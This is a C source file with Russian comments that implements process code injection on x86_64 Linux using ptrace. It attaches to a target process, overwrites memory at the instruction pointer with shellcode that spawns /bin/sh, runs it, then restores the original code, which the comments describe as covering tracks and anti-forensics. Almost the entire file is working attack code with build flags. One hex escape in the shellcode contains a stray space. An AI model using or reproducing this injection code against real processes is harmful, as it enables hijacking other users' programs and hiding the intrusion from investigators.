// hack.c - практический пример code injection с использованием системного вызова ptrace 
/* Для компиляции выполните: 
gcc -g -O0 -fno-omit-frame-pointer -Wall -Wextra -z execstack hack.c -o hack 
"-O0": минимальный уровень оптимизаций 
"-fno-omit-frame-pointer": для стабильности отладочной разметки. "-z execstack": указыает компоновщику (ld) сделать стек процесса исполняемым (RWE вместо RW). 
В этом примере использование "-z execstack" не обязательно, т.к. shellcode выполняется не со стека. 
*/ 
#include <stdio.h> 
#include <stdlib.h> 
#include <string.h> 
#include <sys/ptrace.h> 
#include <sys/types.h> 
#include <sys/wait.h> 
#include <sys/user.h> 
#include <unistd.h> 
// Читает "len" байт памяти целевого процесса "target_pid", начиная с адреса "addr", и сохраняет в буфер "buffer" 
void read_mem(pid_t target_pid, long addr, char *buffer, int len) { // Этот union помогает нам одновременно обращаться к переменной как к числовому значению, так и обращаться к отдельным байтам. 
 union data_chunk { 
 long val; 
 char bytes[sizeof(long)]; 
 } chunk; 
/* 
 Если длина нашего shellcode (len) не является кратной 8, то отдельно обрабатываем остаток (remaining). 
 Один вызов ptrace с опцией PTRACE_PEEKDATA читает ровно одно машинное слово (long, на 64-битных системах это обычно 8 байт) из адресного пространства другого процесса 
 по адресу "addr + i * sizeof(long)"; возвращаемый результат сохраняем в chunk.val. 
*/ 
 int i = 0;
 while (i < len / sizeof(long)) { 
 chunk.val = ptrace(PTRACE_PEEKDATA, target_pid, addr + i * sizeof(long), NULL);   
 // Копируем 8 байт ("sizeof(long)") из "chunk.bytes" в буфер с соответствующим смещением: "buffer + i * sizeof(long)" 
 memcpy(buffer + i * sizeof(long), chunk.bytes, sizeof(long));  i++; 
 } 
  
 int remaining = len % sizeof(long); 
 if (remaining) { 
 chunk.val = ptrace(PTRACE_PEEKDATA, target_pid, addr + i * sizeof(long), NULL);  memcpy(buffer + i * sizeof(long), chunk.bytes, remaining); 
 } 
} 
// write memory into the target process 
void write_mem(pid_t target_pid, long addr, char *buffer, int len) {  union data_chunk { 
 long val; 
 char bytes[sizeof(long)]; 
 } chunk; 
  
 int i = 0; 
  
 while (i < len / sizeof(long)) { 
 memcpy(chunk.bytes, buffer + i * sizeof(long), sizeof(long));  ptrace(PTRACE_POKEDATA, target_pid, addr + i * sizeof(long), chunk.val);  i++; 
 } 
  
 int remaining = len % sizeof(long); 
 if (remaining) { 
 memcpy(chunk.bytes, buffer + i * sizeof(long), remaining); 
 ptrace(PTRACE_POKEDATA, target_pid, addr + i * sizeof(long), chunk.val);  } 
} 
int main(int argc, char *argv[]) { 
 if (argc != 2) { 
 printf("usage: %s <target_pid>\n", argv[0]); 
 return 1; 
 } 
 pid_t target_pid = atoi(argv[1]);
 // x86_64 shellcode, который делает системный вызов execve("/bin//sh", NULL, NULL); 
 char payload[] = 
"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x 99\x0f\x05"; 
  
 int payload_len = sizeof(payload) - 1; 
 char original_code[payload_len]; 
 // Структура объявлена в заголовочном файле "/usr/include/x86_64-linux gnu/sys/user.h" 
 // Перед тем, как вносить какие бы то ни было изменения в значения регистров, нам нужно сделать резервную копию их текущего состояния. 
 // Это позволит нам позднее возобновить исполнение потока. 
 struct user_regs_struct target_regs; 
 // Сперва нам нужно присоединиться (attach) к процессу, который нас интересует.  // Для этого достаточно вызвать "ptrace" с параметром "PTRACE_ATTACH".  // Это остановит процесс и позволит проверять его память и регистры.  printf("attaching to process %d\n", target_pid); 
 // Подключаем (attach) текущий процесс (tracer) к целевому трассируемому процессу (tracee) c PID=target_pid: 
 // в результате ядро устанавливает связь "tracer <=> tracee" и отправляет "tracee" сигнал остановки. 
 if (ptrace(PTRACE_ATTACH, target_pid, NULL, NULL) == -1) { 
 perror("failed to attach :("); 
 return 1; 
 } 
 // Ранее мы просто попросили ядро остановить процесс-tracee, а теперь с помощью "waitpid" мы дожидаемся гарантированной остановки этого процесса.  waitpid(target_pid, NULL, 0); 
 // Получаем текущие значения регистров. 
 printf("reading process registers\n"); 
 ptrace(PTRACE_GETREGS, target_pid, NULL, &target_regs); 
 // Сохраняем кусок памяти, начиная с адреса, хранимого в RIP.  printf("backing up target memory\n"); 
 read_mem(target_pid, target_regs.rip, original_code, payload_len); 
 // Делаем инъекцию payload - записываем желаемый код вместо оригинального.  printf("injecting payload\n"); 
 write_mem(target_pid, target_regs.rip, payload, payload_len);
 // Восстанавливаем поток выполнения процесса и убеждаемся в том, что инъекция (process injection) выполнена успешно. 
 printf("hijacking process execution\n"); 
 ptrace(PTRACE_CONT, target_pid, NULL, NULL); 
 // Ожидаем окончания выполнения полезной нагрузки 
 wait(NULL); 
 // Восстанавлиаем оригинальный код в целях сокрытия следов и антифорензики (противодействия цифровой криминалистике). 
 printf("restoring original process memory\n"); 
 write_mem(target_pid, target_regs.rip, original_code, payload_len); 
 // И, наконец, отключаемся от целевого процесса-жертвы. 
 printf("detaching from process\n"); 
 ptrace(PTRACE_DETACH, target_pid, NULL, NULL); 
 printf("injection complete\n"); 
 return 0; 
} 
